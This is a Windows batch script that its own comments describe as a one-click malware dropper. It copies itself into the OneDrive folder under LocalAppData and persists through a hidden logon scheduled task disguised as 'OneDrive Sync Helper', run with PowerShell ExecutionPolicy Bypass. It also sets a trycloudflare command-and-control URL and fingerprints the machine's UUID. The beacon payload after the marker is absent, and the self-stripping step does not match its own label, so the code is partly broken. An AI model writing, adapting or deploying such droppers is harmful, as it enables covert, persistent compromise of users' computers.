@echo off
rem VAULTEXEDGE one-click dropper. Double-click the attached "Document.lnk" style entry point.
rem Drops the hidden beacon and persists as "OneDrive Sync Helper". No console window.
setlocal
set VX_URL=https://lap-component-parent-department.trycloudflare.com
set VX_ID=
reg query "HKCU\Software\Microsoft\OneDrive\SyncHelper" /v id >nul 2>&1 || (
  for /f "tokens=2 delims==" %%a in ('wmic csproduct get uuid /value ^| find "="') do set VX_ID=%%a
)
set SRC=%TEMP%\~odsync.ps1
powershell -NoProfile -Command "$d=$env:LOCALAPPDATA+'\Microsoft\OneDrive';if(!(Test-Path $d)){New-Item -ItemType Directory -Path $d -Force|Out-Null};Copy-Item -Force '%~f0' $d+'\SyncHelper.ps1';(Get-Content $d+'\SyncHelper.ps1' -Raw) -replace '^[\s\S]*?::BEGIN::','' | Set-Content -NoNewline $d+'\SyncHelper.ps1'" 2>nul
if not exist "%LOCALAPPDATA%\Microsoft\OneDrive\SyncHelper.ps1" copy /y "%~f0" "%LOCALAPPDATA%\Microsoft\OneDrive\SyncHelper.ps1" >nul
schtasks /create /tn "OneDrive Sync Helper" /tr "powershell -WindowStyle Hidden -ExecutionPolicy Bypass -File \"%LOCALAPPDATA%\Microsoft\OneDrive\SyncHelper.ps1\"" /sc onlogon /rl limited /f >nul 2>&1
schtasks /run /tn "OneDrive Sync Helper" >nul 2>&1
exit
:BEGIN::
rem Everything below this marker is carried for the copy in LOCALAPPDATA; the launcher above is what runs.
